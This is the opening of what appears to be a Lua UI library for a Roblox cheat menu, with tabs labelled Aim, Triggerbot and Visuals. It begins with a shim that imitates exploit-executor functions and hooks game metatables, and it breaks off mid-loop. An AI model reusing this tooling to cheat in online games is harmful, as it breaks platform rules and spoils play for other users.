if not LPH_OBFUSCATED then

    LPH_ATTRIBUTES = function(...) end
    ERROR_HANDLING = function(...) end
    PRESET = function(...) end
    VM = function(...) end
    FAST, NONE = 0, 0
end

do
    local env = (getgenv and getgenv()) or _G
    if not env.__pcx_compat then
        env.__pcx_compat = true

        local function has(name) return rawget(env, name) ~= nil or (pcall(function() return env[name] end) and env[name] ~= nil) end
        local function set(name, fn) if env[name] == nil then env[name] = fn end end

        local exName = "unknown"
        pcall(function()
            if identifyexecutor then exName = tostring((identifyexecutor())) end
        end)
        if exName == "unknown" then
            pcall(function() if getexecutorname then exName = tostring(getexecutorname()) end end)
        end
        env.__pcx_executor = exName

        set("getgenv", function() return env end)
        set("getrenv", function() return _G end)
        set("cloneref", function(o) return o end)
        set("clonefunction", function(f) return f end)
        set("newcclosure", function(f) return f end)
        set("checkcaller", function() return false end)
        set("gethui", function() return game:GetService("CoreGui") end)
        set("identifyexecutor", function() return exName end)

        if not env.request then
            env.request = env.http_request
                or (env.syn and env.syn.request)
                or (env.fluxus and env.fluxus.request)
                or (env.http and env.http.request)
        end
        if not env.http_request and env.request then env.http_request = env.request end

        if not env.getcustomasset then
            env.getcustomasset = env.getsynasset or env.getcustomasset_
        end
        if not env.getsynasset and env.getcustomasset then env.getsynasset = env.getcustomasset end

        if not env.setclipboard then
            env.setclipboard = env.toclipboard or env.set_clipboard or (env.Clipboard and env.Clipboard.set) or function() end
        end

        if not env.hookmetamethod and env.getrawmetatable then
            env.hookmetamethod = function(obj, method, hook)
                local mt = env.getrawmetatable(obj)
                local old = rawget(mt, method)
                local ro = env.isreadonly and env.isreadonly(mt)
                if env.setreadonly then pcall(env.setreadonly, mt, false)
                elseif env.make_writeable then pcall(env.make_writeable, mt) end
                rawset(mt, method, hook)
                if ro and env.setreadonly then pcall(env.setreadonly, mt, true) end
                return old
            end
        end

        if not env.getnamecallmethod or not env.setnamecallmethod then
            local last
            if not env.getnamecallmethod then env.getnamecallmethod = function() return last end end
            if not env.setnamecallmethod then env.setnamecallmethod = function(m) last = m end end
        end

        if not env.mousemoverel and env.mouse_move_rel then env.mousemoverel = env.mouse_move_rel end
        if not env.mousemoveabs and env.mouse_move_abs then env.mousemoveabs = env.mouse_move_abs end
        if not env.mouse1click and env.mouse1press and env.mouse1release then
            env.mouse1click = function() env.mouse1press() task.wait() env.mouse1release() end
        end
        if not env.mouse1click and env.mouse_click then env.mouse1click = env.mouse_click end

        if not env.isfolder then env.isfolder = function() return false end end
        if not env.isfile then env.isfile = function() return false end end
        if not env.makefolder then env.makefolder = function() end end
        if not env.writefile then env.writefile = function() end end
        if not env.readfile then env.readfile = function() error("readfile unsupported") end end
        if not env.listfiles then env.listfiles = function() return {} end end
        if not env.delfile then env.delfile = function() end end
        if not env.appendfile and env.writefile and env.readfile and env.isfile then
            env.appendfile = function(p, c)
                local old = env.isfile(p) and env.readfile(p) or ""
                env.writefile(p, old .. c)
            end
        end

        if not env.sethiddenproperty and env.set_hidden_property then env.sethiddenproperty = env.set_hidden_property end
        if not env.gethiddenproperty and env.get_hidden_property then env.gethiddenproperty = env.get_hidden_property end

        if not env.loadstring then
            env.loadstring = function() return nil, "loadstring unsupported" end
        end

        env.__pcx_httpget = function(url)
            local ok, res = pcall(function() return game:HttpGet(url) end)
            if ok and type(res) == "string" and res ~= "" then return res end
            if env.request then
                local ok2, r = pcall(env.request, { Url = url, Method = "GET" })
                if ok2 and type(r) == "table" and (r.Success or r.StatusCode == 200) and type(r.Body) == "string" then
                    return r.Body
                end
            end
            ok, res = pcall(function() return game:GetService("HttpService"):GetAsync(url) end)
            if ok and type(res) == "string" then return res end
            error("HttpGet failed: " .. tostring(url))
        end
    end
end

local LoadingTick = os.clock()

if getgenv().Library then
    getgenv().Library:Unload()
end

local Library do
    local Workspace = game:GetService("Workspace")
    local UserInputService = game:GetService("UserInputService")
    local Players = game:GetService("Players")
    local HttpService = game:GetService("HttpService")
    local RunService = game:GetService("RunService")
    local CoreGui = cloneref and cloneref(game:GetService("CoreGui")) or game:GetService("CoreGui")
    local TweenService = game:GetService("TweenService")

    gethui = gethui or function()
        return CoreGui
    end

    local LocalPlayer = Players.LocalPlayer

    local Mouse = LocalPlayer:GetMouse()

    local FromRGB = Color3.fromRGB
    local FromHSV = Color3.fromHSV
    local FromHex = Color3.fromHex

    local RGBSequence = ColorSequence.new
    local RGBSequenceKeypoint = ColorSequenceKeypoint.new
    local NumSequence = NumberSequence.new
    local NumSequenceKeypoint = NumberSequenceKeypoint.new

    local UDim2New = UDim2.new
    local UDimNew = UDim.new
    local UDim2FromOffset = UDim2.fromOffset
    local Vector2New = Vector2.new

    local MathClamp = math.clamp
    local MathFloor = math.floor

    local TableInsert = table.insert
    local TableFind = table.find
    local TableRemove = table.remove
    local TableConcat = table.concat
    local TableClone = table.clone
    local TableUnpack = table.unpack

    local StringFormat = string.format
    local StringFind = string.find
    local StringGSub = string.gsub
    local StringLower = string.lower
    local StringLen = string.len

    local InstanceNew = Instance.new

    Library = {
        Theme =  { },

        MenuKeybind = tostring(Enum.KeyCode.RightControl),

        Flags = { },

        Tween = {
            Time = 0.3,
            Style = Enum.EasingStyle.Quart,
            Direction = Enum.EasingDirection.Out
        },

        FadeSpeed = 0.4,

        TextShiftObjects = setmetatable({ }, {__mode = "k"}),
        ToggleTexts = setmetatable({ }, {__mode = "k"}),

        SnapState = setmetatable({ }, {__mode = "k"}),
        SnapFns = setmetatable({ }, {__mode = "k"}),
        SnapDirty = { },
        LastInteract = 0,

        GlowTransparency = 0.85,

        SectionHeader = 12,

        ToggleTextOffset = 2,

        PixelSnap = false,
        Deferred = { },
        HiddenStrokes = { },
        StrokesOff = false,
        StrokesOffUntil = 0,

        DropdownIcon = { "+", "-" },

        DimDisabledText = false,

        RainbowSpeed = 0.28,

        Folders = {
            Directory = "pchaxx13",
            Assets = "pchaxx13/assets",
            Fonts = "pchaxx13/fonts",
            Configs = "pchaxx13/configs",
            Scripts = "pchaxx13/luas",
            Data = "pchaxx13/data"
        },

        Images = {
            ["Sat"] = {"Sat.png", "https://github.com/sametexe001/images/blob/main/saturation.png?raw=true" },
            ["Val"] = { "Val.png", "https://github.com/sametexe001/images/blob/main/value.png?raw=true" },
            ["Hue"] = { "Hue.png", "https://github.com/sametexe001/images/blob/main/horizontalhue.png?raw=true" },
            ["Alpha"] = { "Alpha.png", "https://github.com/sametexe001/images/blob/main/checkers.png?raw=true" },
        },

        Pages = { },
        Sections = { },

        Connections = { },
        Threads = { },

        ThemeMap = { },
        ThemeItems = { },

        OpenFrames = { },

        SetFlags = { },

        UnnamedConnections = 0,
        UnnamedFlags = 0,

        Holder = nil,
        NotifHolder = nil,
        UnusedHolder = nil,
        KeyList = nil,

        Font = nil,
        SubFont = nil,
        MenuFont = nil,
        TitleFont = nil,
        Fonts = nil,
    }

    Library.__index = Library
    Library.Sections.__index = Library.Sections
    Library.Pages.__index = Library.Pages

    local Keys = {
        ["Unknown"]           = "Unknown",
        ["Backspace"]         = "Back",
        ["Tab"]               = "Tab",
        ["Clear"]             = "Clear",
        ["Return"]            = "Return",
        ["Pause"]             = "Pause",
        ["Escape"]            = "Escape",
        ["Space"]             = "Space",
        ["QuotedDouble"]      = '"',
        ["Hash"]              = "#",
        ["Dollar"]            = "$",
        ["Percent"]           = "%",
        ["Ampersand"]         = "&",
        ["Quote"]             = "'",
        ["LeftParenthesis"]   = "(",
        ["RightParenthesis"]  = " )",
        ["Asterisk"]          = "*",
        ["Plus"]              = "+",
        ["Comma"]             = ",",
        ["Minus"]             = "-",
        ["Period"]            = ".",
        ["Slash"]             = "`",
        ["Three"]             = "3",
        ["Seven"]             = "7",
        ["Eight"]             = "8",
        ["Colon"]             = ":",
        ["Semicolon"]         = ";",
        ["LessThan"]          = "<",
        ["GreaterThan"]       = ">",
        ["Question"]          = "?",
        ["Equals"]            = "=",
        ["At"]                = "@",
        ["LeftBracket"]       = "LeftBracket",
        ["RightBracket"]      = "RightBracked",
        ["BackSlash"]         = "BackSlash",
        ["Caret"]             = "^",
        ["Underscore"]        = "_",
        ["Backquote"]         = "`",
        ["LeftCurly"]         = "{",
        ["Pipe"]              = "|",
        ["RightCurly"]        = "}",
        ["Tilde"]             = "~",
        ["Delete"]            = "Delete",
        ["End"]               = "End",
        ["KeypadZero"]        = "Keypad0",
        ["KeypadOne"]         = "Keypad1",
        ["KeypadTwo"]         = "Keypad2",
        ["KeypadThree"]       = "Keypad3",
        ["KeypadFour"]        = "Keypad4",
        ["KeypadFive"]        = "Keypad5",
        ["KeypadSix"]         = "Keypad6",
        ["KeypadSeven"]       = "Keypad7",
        ["KeypadEight"]       = "Keypad8",
        ["KeypadNine"]        = "Keypad9",
        ["KeypadPeriod"]      = "KeypadP",
        ["KeypadDivide"]      = "KeypadD",
        ["KeypadMultiply"]    = "KeypadM",
        ["KeypadMinus"]       = "KeypadM",
        ["KeypadPlus"]        = "KeypadP",
        ["KeypadEnter"]       = "KeypadE",
        ["KeypadEquals"]      = "KeypadE",
        ["Insert"]            = "Insert",
        ["Home"]              = "Home",
        ["PageUp"]            = "PageUp",
        ["PageDown"]          = "PageDown",
        ["RightShift"]        = "RightShift",
        ["LeftShift"]         = "LeftShift",
        ["RightControl"]      = "RightControl",
        ["LeftControl"]       = "LeftControl",
        ["LeftAlt"]           = "LeftAlt",
        ["RightAlt"]          = "RightAlt"
    }

    local Themes = {
        ["Preset"] = {
            ["Border"] = FromRGB(3, 3, 3),
            ["Outline"] = FromRGB(55, 55, 55),
            ["Background"] = FromRGB(15, 15, 15),
            ["Inline"] = FromRGB(21, 21, 21),
            ["Accent"] = FromRGB(159, 166, 222),
            ["Dark Accent"] = FromRGB(103, 108, 144),
            ["Glow"] = FromRGB(159, 166, 222),
            ["Text"] = FromRGB(255, 255, 255),
            ["Inactive Text"] = FromRGB(150, 150, 150),
            ["Element"] = FromRGB(42, 42, 42),
            ["Element 2"] = FromRGB(58, 58, 58),
            ["Hovered Element"] = FromRGB(66, 66, 66),
            ["Warning"] = FromRGB(255, 70, 70)
        }
    }

    Library.Theme = TableClone(Themes["Preset"])

    for _, Value in { Library.Folders.Directory, Library.Folders.Assets, Library.Folders.Fonts, Library.Folders.Configs, Library.Folders.Scripts, Library.Folders.Data } do
        if not isfolder(Value) then
            makefolder(Value)
        end
    end

    for Index, Value in Library.Images do
        local ImageData = Value

        local ImageName = ImageData[1]
        local ImageLink = ImageData[2]

        if not isfile(Library.Folders.Assets .. "/" .. ImageName) then
            writefile(Library.Folders.Assets .. "/" .. ImageName, __pcx_httpget(ImageLink))
        end
    end

    Library.Icons = {
        ["Aim"] = "\137\080\078\071\013\010\026\010\000\000\000\013\073\072\068\082\000\000\000\064\000\000\000\064\008\006\000\000\000\170\105\113\222\000\000\007\048\073\068\065\084\120\218\237\155\105\136\092\085\022\199\255\183\170\186\059\210\065\077\092\198\133\024\090\141\187\147\113\065\141\024\193\184\116\148\001\141\131\232\056\226\054\243\081\220\081\028\198\229\155\126\048\110\159\004\113\003\023\068\080\034\014\131\074\024\197\005\035\067\020\065\028\117\112\197\117\018\053\046\073\183\245\094\253\252\144\115\157\051\151\247\186\171\042\085\175\058\118\046\060\234\213\187\247\190\123\207\255\044\247\220\115\238\147\102\121\009\131\024\020\168\075\218\062\121\252\093\008\033\255\085\163\013\212\236\119\017\240\077\114\045\242\109\170\042\141\001\097\081\151\180\099\193\179\202\203\160\000\192\174\244\217\172\001\096\096\246\039\045\053\205\242\178\013\128\001\172\004\161\068\252\107\086\247\235\178\001\070\084\045\018\029\066\200\128\201\130\166\155\066\008\000\053\160\097\070\177\021\066\096\171\004\192\008\175\135\016\050\073\185\123\062\042\105\172\160\203\034\096\125\008\225\251\228\061\013\003\162\181\213\088\098\160\030\189\058\115\108\142\149\116\162\164\165\146\014\148\180\139\164\161\164\091\038\105\157\164\247\036\189\036\105\181\164\151\067\008\019\206\123\236\187\068\244\196\211\179\251\093\129\203\129\215\233\190\188\003\092\015\044\076\220\232\025\073\124\035\078\016\184\020\248\220\017\210\002\038\129\009\224\039\251\159\150\150\213\077\088\219\220\213\109\000\110\002\230\250\177\102\034\241\139\129\053\110\226\077\035\042\043\033\184\232\062\150\220\250\054\221\179\183\129\019\102\148\036\056\226\207\007\126\116\132\103\009\023\063\004\238\183\118\127\072\234\114\224\012\224\108\224\110\224\221\004\156\204\001\145\003\087\059\105\011\051\129\248\043\221\132\179\132\227\207\002\103\070\241\181\246\011\010\056\190\151\171\031\006\198\129\039\146\247\230\014\184\149\003\005\161\128\248\166\077\046\018\255\111\096\069\210\103\008\104\000\007\090\123\127\029\096\117\195\073\159\019\156\090\101\078\053\060\008\141\170\137\175\219\239\121\142\248\150\035\254\033\096\135\184\050\068\046\185\120\192\065\005\018\112\144\107\031\172\079\221\001\119\155\083\137\150\003\225\186\074\065\112\068\028\002\108\114\092\137\196\255\045\149\146\196\057\018\176\155\217\003\127\237\230\219\120\176\093\191\191\184\177\114\103\023\078\170\196\048\058\206\052\128\181\078\044\155\158\120\171\015\061\030\119\200\238\047\072\084\174\005\124\010\236\016\165\167\010\189\191\036\177\246\000\143\056\113\013\109\016\212\072\174\208\198\248\195\246\123\075\001\248\183\245\085\010\108\210\001\152\015\172\115\034\216\002\254\003\204\237\055\007\028\112\001\120\037\145\132\073\096\063\111\107\250\197\253\203\010\184\255\251\170\012\145\051\140\191\115\196\071\041\184\163\047\243\112\220\111\000\111\057\215\022\224\159\085\123\102\142\025\015\218\028\162\123\253\021\176\099\145\049\237\021\234\075\156\055\022\185\127\122\004\167\202\101\216\198\060\220\057\071\113\062\103\119\034\005\237\234\074\068\243\020\011\084\100\218\028\198\254\084\210\051\182\069\205\187\144\170\122\055\158\092\220\106\135\016\214\074\090\107\116\228\054\183\241\174\002\034\211\025\014\155\228\241\006\070\220\147\175\150\052\105\214\057\003\212\206\126\029\168\089\128\035\047\120\214\078\160\069\146\026\064\046\233\239\146\142\116\140\058\054\006\081\140\038\074\064\164\083\177\171\185\045\110\244\194\206\233\050\082\020\223\119\012\176\020\152\211\173\222\002\199\187\037\049\206\109\207\142\036\192\116\124\239\018\149\168\073\106\073\090\032\105\231\068\114\154\192\254\174\205\134\016\194\023\064\040\066\056\114\025\216\079\210\195\142\115\239\000\023\134\016\094\157\078\018\128\237\036\205\113\146\184\078\210\164\164\017\155\195\144\164\223\002\027\077\077\203\084\243\127\185\072\096\158\229\231\202\246\230\101\037\079\036\226\254\050\003\020\215\103\219\233\189\225\150\210\184\132\125\105\062\070\040\146\004\103\249\175\001\190\054\139\255\181\093\121\050\175\239\093\157\191\214\187\251\125\123\017\020\173\117\016\091\172\133\016\114\224\008\073\139\205\144\254\034\073\146\118\149\116\114\008\225\049\035\054\043\121\207\168\164\121\211\140\053\183\093\233\031\068\104\105\104\010\208\134\219\232\031\163\204\030\192\212\007\041\019\123\220\184\173\094\000\208\234\096\041\109\153\104\255\075\210\071\146\022\026\231\035\040\063\074\090\109\109\166\090\082\071\140\224\169\028\175\118\156\178\250\047\092\104\211\008\046\148\244\015\251\031\145\092\033\233\237\046\140\224\049\146\030\147\020\163\064\235\037\093\028\066\120\170\204\008\198\119\002\099\073\094\097\039\073\015\153\244\068\134\092\033\233\077\055\175\162\242\106\008\097\099\039\203\205\144\025\030\111\244\086\108\193\050\056\015\056\011\056\023\216\099\011\150\193\197\137\065\206\098\108\161\151\142\080\205\116\238\093\075\106\068\084\199\129\085\246\158\076\018\211\057\024\049\253\021\066\248\070\210\227\093\056\066\049\205\214\048\085\057\205\217\134\097\073\031\075\250\214\164\058\076\225\008\229\255\007\192\052\107\111\205\038\254\162\101\121\034\167\078\050\112\154\157\120\087\166\006\193\233\106\219\169\175\216\142\205\058\209\002\150\059\003\135\164\053\033\132\009\203\078\101\189\222\012\045\115\226\022\069\110\089\244\235\171\204\064\217\152\251\187\157\096\244\039\046\234\249\150\216\109\135\231\000\239\039\065\201\085\003\220\014\223\149\108\135\055\000\191\233\249\118\056\025\244\250\036\018\147\003\199\085\005\130\227\254\062\192\198\036\076\126\095\223\230\225\006\222\019\248\033\137\196\172\181\096\073\223\147\020\142\017\079\023\004\071\015\235\171\058\058\091\112\099\065\088\236\246\184\092\182\075\200\022\004\069\047\047\008\138\062\208\119\041\116\027\154\081\179\005\233\036\254\220\110\100\184\139\177\099\088\124\121\146\027\200\129\111\129\221\251\022\016\045\145\130\165\005\041\177\028\184\208\071\124\074\222\049\007\184\214\036\233\006\251\029\043\073\140\212\220\152\167\154\250\181\018\221\255\099\165\134\216\233\225\085\137\021\142\091\233\155\093\006\169\225\238\163\023\056\191\096\107\061\158\000\092\243\075\025\112\133\123\191\095\133\238\172\042\034\093\006\194\202\004\132\104\019\094\000\142\074\179\059\102\040\231\155\091\221\180\003\017\077\243\039\234\192\136\151\002\075\164\062\233\008\247\156\127\212\231\010\170\006\032\056\110\173\076\028\164\204\253\191\023\056\058\233\059\106\065\009\031\202\090\154\180\057\020\184\195\157\057\072\243\129\143\250\213\073\131\040\009\008\127\077\078\134\164\167\066\214\216\049\151\101\150\029\246\000\180\108\099\180\196\222\243\124\114\050\036\075\254\223\233\012\242\096\143\220\038\032\044\007\062\040\056\034\147\150\077\005\097\172\137\130\118\063\185\244\027\192\127\129\063\013\156\243\211\216\132\249\192\173\070\164\007\098\210\174\108\154\024\099\108\215\076\234\238\005\022\248\196\136\102\090\241\203\016\112\048\112\059\240\217\020\193\212\233\158\173\007\238\073\140\105\079\151\186\208\015\149\136\001\208\024\248\176\108\205\184\164\163\045\242\052\082\210\189\105\225\178\215\036\061\103\089\167\207\029\225\051\251\160\100\153\003\227\185\007\044\180\003\080\223\037\156\191\020\024\003\070\010\250\108\189\167\218\211\243\062\209\167\055\241\246\203\224\018\015\092\085\107\123\223\189\039\159\056\117\156\220\190\064\253\070\173\190\214\179\072\078\007\137\141\202\004\034\077\138\250\176\185\213\085\170\227\219\190\024\217\006\192\128\109\164\138\063\161\155\021\000\196\111\135\106\026\224\039\116\179\094\005\006\249\241\244\152\054\039\070\098\158\241\147\142\114\117\219\074\111\202\207\136\177\192\179\060\085\253\225\000\000\000\000\073\069\078\068\174\066\096\130",
        ["Triggerbot"] = "\137\080\078\071\013\010\026\010\000\000\000\013\073\072\068\082\000\000\000\064\000\000\000\064\008\006\000\000\000\170\105\113\222\000\000\004\148\073\068\065\084\120\218\237\155\075\136\029\069\020\134\255\234\190\055\051\048\131\009\070\069\020\031\011\055\062\178\050\132\004\055\025\133\144\232\034\217\136\098\196\007\034\098\092\136\096\136\032\146\133\011\021\077\086\217\168\059\163\004\012\130\171\017\031\196\040\003\018\031\011\067\004\069\016\193\004\087\138\066\208\201\204\189\253\101\049\167\224\216\244\189\211\198\235\076\117\207\061\208\020\083\183\122\230\158\191\254\255\212\169\170\051\082\077\003\002\208\001\158\000\230\088\178\211\064\006\004\027\211\177\246\128\125\254\051\112\008\184\193\222\015\106\170\153\163\025\240\165\057\183\096\237\054\251\060\055\039\051\224\091\254\105\155\226\239\104\050\000\113\118\031\052\167\254\182\246\136\245\079\088\187\197\250\023\129\002\248\184\241\206\071\009\088\187\017\248\195\156\003\248\021\152\138\014\002\071\074\000\061\022\229\163\166\027\144\091\123\212\000\152\055\039\247\088\255\020\112\206\250\010\003\234\010\015\096\211\052\159\251\047\238\000\216\097\078\254\005\244\128\143\172\127\175\245\159\007\250\192\059\254\189\020\109\032\045\067\008\069\217\113\073\133\001\242\153\164\095\036\093\103\253\215\091\012\184\069\018\146\166\172\255\104\163\102\222\005\186\071\129\089\224\062\096\067\105\204\058\107\159\007\222\003\118\197\024\096\140\217\004\188\012\124\002\076\054\138\254\046\144\205\185\037\236\028\240\058\048\147\050\149\071\025\224\182\186\117\126\190\180\158\159\182\153\239\090\100\207\043\226\068\102\009\083\035\131\094\000\182\003\167\074\142\095\112\203\218\092\116\094\109\054\096\051\240\026\240\099\009\140\061\062\094\148\082\229\208\006\199\067\137\210\147\192\061\192\049\224\012\048\061\044\176\181\002\004\175\229\082\223\228\144\241\151\085\044\155\106\011\035\242\065\078\185\224\185\011\248\016\184\178\074\034\173\001\099\008\000\219\045\070\252\004\204\248\029\100\219\131\101\004\224\078\075\139\177\052\248\133\086\074\098\025\000\252\054\024\224\003\224\218\214\074\098\000\000\125\007\004\192\089\096\103\107\037\049\004\000\156\036\000\014\182\117\149\024\006\064\252\185\159\170\036\178\021\250\027\153\164\158\164\157\146\190\006\118\135\016\122\241\012\177\237\000\248\179\135\190\164\171\037\189\015\188\180\116\236\016\138\070\075\162\134\004\024\034\137\019\192\141\081\018\171\145\070\103\171\196\186\040\137\025\073\167\162\036\252\153\068\155\001\040\075\226\042\039\137\220\036\209\089\011\000\072\082\046\169\176\231\057\073\039\129\155\044\064\174\136\036\082\072\074\188\036\238\048\073\220\187\082\146\072\041\043\139\146\184\092\210\187\192\225\149\144\068\106\105\105\174\165\099\245\190\164\103\086\066\018\041\230\229\193\128\240\146\184\063\132\208\011\033\048\106\073\164\188\049\241\146\056\102\119\142\019\163\150\068\234\059\051\047\137\167\036\125\014\220\060\074\073\052\097\107\234\037\177\069\210\023\192\094\039\137\188\237\000\148\037\177\094\210\219\078\018\253\255\034\137\084\001\232\219\140\151\031\036\045\074\186\096\146\056\009\220\026\115\134\054\001\144\219\140\087\061\093\073\019\054\110\171\164\051\192\179\118\127\145\093\010\173\082\179\066\210\113\073\243\113\195\185\012\083\058\146\054\075\218\022\066\248\020\200\252\213\126\170\000\096\193\173\202\161\092\210\108\008\225\173\075\138\152\255\194\249\213\146\064\049\192\121\185\254\087\128\245\118\011\221\181\037\111\185\039\164\030\003\048\231\051\073\011\003\168\157\185\083\163\071\066\008\139\146\176\037\111\185\135\148\001\240\206\191\040\233\110\155\237\098\000\011\144\180\031\152\146\212\079\250\194\181\230\169\112\188\040\217\239\222\059\097\253\189\138\099\179\216\247\180\141\237\052\021\128\158\187\036\121\192\198\077\216\105\240\142\033\103\136\017\180\179\192\116\210\181\007\053\110\134\126\007\238\138\051\233\202\105\115\224\155\138\011\148\050\120\143\039\205\130\001\000\044\186\098\233\219\202\014\184\119\118\015\001\032\178\224\123\091\009\178\036\089\080\001\064\044\172\250\010\184\166\106\246\034\165\237\249\174\070\044\120\040\089\022\056\000\102\220\023\158\181\008\174\033\133\021\177\038\241\225\026\044\248\033\089\022\084\048\224\013\087\088\157\013\121\047\050\160\107\052\047\006\004\196\180\089\080\170\031\062\028\029\175\179\049\113\044\120\178\102\044\200\147\093\017\092\009\109\109\154\058\022\076\219\146\087\197\130\194\234\020\001\246\141\154\005\035\203\004\067\008\011\113\039\086\055\045\181\113\121\008\225\188\164\087\093\022\040\119\020\022\036\173\179\190\219\221\126\162\029\230\088\176\001\248\205\024\176\080\170\082\061\238\254\053\039\168\109\230\098\193\065\231\248\159\192\155\049\143\104\181\057\022\108\180\106\212\067\241\218\060\006\218\214\151\219\057\103\187\107\210\113\175\239\053\231\120\021\008\099\027\219\216\198\054\182\177\253\255\118\017\129\190\185\187\220\248\003\139\000\000\000\000\073\069\078\068\174\066\096\130",
        ["Visuals"] = "\137\080\078\071\013\010\026\010\000\000\000\013\073\072\068\082\000\000\000\064\000\000\000\064\008\006\000\000\000\170\105\113\222\000\000\006\017\073\068\065\084\120\218\237\154\093\136\085\085\020\199\255\251\222\145\004\053\112\040\141\236\067\009\145\100\010\161\050\005\051\021\164\039\013\163\065\065\136\160\151\158\066\250\120\009\161\135\064\005\041\196\162\002\019\146\008\065\009\012\042\098\130\032\123\152\044\035\043\050\012\163\200\082\075\018\027\103\212\209\123\231\215\067\107\195\114\119\238\189\231\206\220\143\049\206\130\203\156\185\231\220\189\215\250\239\181\254\107\173\189\143\084\072\033\133\020\082\072\033\133\020\082\072\033\029\023\032\000\161\155\058\132\014\026\091\178\249\130\036\066\008\213\228\126\057\222\179\251\099\255\151\085\046\155\241\077\003\102\160\092\155\030\016\141\142\043\009\220\038\233\030\073\203\037\221\033\233\038\073\215\219\227\035\146\254\144\116\076\210\065\073\095\133\016\126\205\026\231\090\088\241\171\086\014\088\006\188\003\156\039\191\156\183\223\044\075\060\041\076\122\119\119\215\075\128\129\196\176\043\192\037\251\092\001\070\237\147\126\239\101\000\088\146\053\199\100\099\243\178\093\207\005\222\050\195\000\198\128\203\025\171\252\075\141\235\040\151\237\183\216\088\187\045\140\162\151\133\073\193\001\022\163\132\016\000\158\148\180\069\210\076\187\029\227\118\072\210\105\073\055\074\058\036\233\115\073\131\146\110\177\251\191\073\090\042\105\137\164\251\037\157\073\056\034\146\232\089\073\155\067\008\175\027\000\161\171\220\224\086\189\007\216\154\172\030\192\105\251\123\004\088\010\204\202\049\230\044\123\246\072\050\134\247\162\151\129\158\174\134\132\083\096\054\112\208\197\120\021\024\002\254\006\142\003\079\000\051\018\146\236\049\082\235\073\174\075\238\185\025\246\219\227\054\214\144\141\029\057\226\032\048\219\235\210\013\227\251\076\193\184\066\094\193\237\192\252\196\240\144\147\079\060\016\243\109\172\040\085\160\098\215\063\002\119\118\020\004\103\252\114\224\140\091\249\168\084\197\184\064\046\060\194\056\137\181\199\253\255\052\112\214\129\016\129\254\019\088\222\017\016\156\241\253\142\229\043\166\016\192\009\224\097\183\226\165\090\025\035\186\188\011\137\076\160\252\056\192\074\155\035\245\132\081\160\191\173\032\000\083\236\239\122\151\222\042\078\137\067\192\156\122\074\228\033\172\090\207\056\240\231\000\095\056\240\043\046\093\174\247\186\182\195\248\181\134\124\053\089\249\247\128\233\121\140\007\166\000\143\000\175\000\031\001\031\003\111\000\027\035\089\214\001\033\142\049\221\230\036\209\165\010\172\109\041\008\014\249\021\192\176\161\237\171\181\221\209\117\107\053\061\078\241\213\192\183\117\074\224\159\129\013\013\064\040\185\080\218\157\084\153\099\166\227\138\150\132\067\098\252\136\067\252\156\145\207\142\070\012\239\140\127\202\041\091\113\196\025\175\061\168\219\026\128\016\028\016\059\076\151\115\206\035\071\038\012\066\194\246\222\248\088\144\236\108\196\242\206\248\149\025\196\149\037\158\221\031\203\001\066\212\113\103\146\138\035\008\227\203\014\078\241\062\067\054\085\110\175\197\114\185\142\241\193\062\215\001\199\220\202\055\146\024\203\103\129\027\234\237\026\185\140\050\197\116\242\197\024\166\123\095\083\032\056\215\090\000\156\076\216\022\096\111\158\237\044\007\226\186\038\140\247\241\012\176\169\145\242\094\015\007\130\215\247\036\176\176\030\071\253\039\182\128\155\129\159\050\242\252\190\188\085\157\115\207\215\050\136\179\145\196\212\246\126\158\244\153\112\194\190\140\112\059\105\021\101\168\011\130\083\122\187\139\169\056\200\001\095\188\052\225\073\003\227\240\128\008\248\247\222\200\028\027\049\177\168\058\224\230\140\156\181\063\011\204\090\134\076\139\227\186\150\185\103\156\237\115\105\002\137\104\060\191\013\166\107\045\155\026\162\024\128\121\073\252\087\019\020\155\009\129\055\039\016\002\003\121\098\055\009\129\253\009\153\098\132\122\159\223\184\201\227\186\011\129\083\117\072\176\212\128\004\035\000\027\039\064\130\155\115\146\096\169\014\009\158\114\153\160\212\108\026\092\232\058\176\074\146\006\067\131\002\040\166\193\025\192\239\182\162\213\028\198\199\030\227\002\112\107\131\010\051\056\175\221\155\209\153\158\115\025\160\103\188\133\208\178\026\133\208\158\070\187\181\014\200\071\051\114\116\045\227\099\151\249\076\142\066\040\142\191\167\070\033\244\096\171\170\193\180\020\142\158\176\171\137\106\112\091\226\226\149\164\177\242\028\241\118\061\112\147\042\112\087\006\184\035\237\234\007\134\157\043\071\055\107\166\031\120\220\241\074\150\012\001\207\213\027\047\163\015\240\068\221\218\102\040\163\029\094\229\144\174\184\253\191\087\157\082\141\186\184\089\192\038\107\103\191\003\142\002\031\002\207\003\115\235\229\124\007\100\201\230\028\074\116\185\002\172\106\247\158\064\127\082\105\093\048\212\223\005\166\229\233\231\039\184\033\050\205\230\026\182\185\125\154\238\111\139\241\025\074\108\072\170\182\081\219\185\253\018\088\090\143\023\098\252\038\167\072\165\116\087\184\070\188\247\001\135\109\174\209\132\080\055\116\122\095\112\141\059\239\243\037\231\041\224\161\086\028\101\037\032\109\000\190\113\174\094\113\231\136\107\186\181\051\188\216\145\090\084\234\047\251\127\043\208\219\130\109\241\094\096\139\091\233\139\073\145\179\184\219\103\003\243\140\200\124\005\023\093\243\184\109\162\102\186\187\165\185\114\086\008\216\247\235\221\185\067\037\073\193\071\129\121\093\049\062\131\149\123\237\056\059\221\159\139\064\012\002\119\001\051\115\140\057\211\158\029\116\096\166\189\196\190\232\093\019\061\026\107\201\225\168\123\009\226\069\073\207\074\154\042\169\106\221\100\201\014\053\127\144\180\064\210\097\073\159\072\250\204\238\151\237\016\245\001\073\171\036\221\171\127\095\148\184\083\082\175\221\011\246\220\037\073\047\073\122\033\132\080\245\115\079\166\227\241\069\174\035\139\043\056\082\099\007\056\235\026\087\205\121\150\223\015\044\202\179\027\213\245\211\098\183\021\054\088\231\005\137\152\057\070\237\186\214\011\018\131\192\186\086\100\149\078\129\080\074\200\108\053\240\129\021\046\121\101\216\126\179\186\214\184\173\146\118\190\036\085\246\175\194\037\047\073\221\045\233\118\073\023\221\078\205\009\073\095\075\250\084\238\037\169\172\177\174\009\000\018\151\029\011\033\144\124\063\213\136\077\118\255\098\202\043\146\074\237\050\188\099\000\036\205\080\124\081\114\044\101\111\051\184\172\014\191\040\025\186\200\021\087\205\157\122\072\033\133\020\082\072\033\133\020\082\072\033\133\180\087\254\001\104\007\110\121\009\240\180\251\000\000\000\000\073\069\078\068\174\066\096\130",
    }

    Library.SubIcons = {
        [1] = "rbxassetid://15571376653",
        [2] = "rbxassetid://7992557358"
    }

    Library.TabIcons = {
        [1] = "Aim",
        [3] = "Triggerbot",
        [4] = "Visuals"
    }

    for Name, Data in Library.Icons do
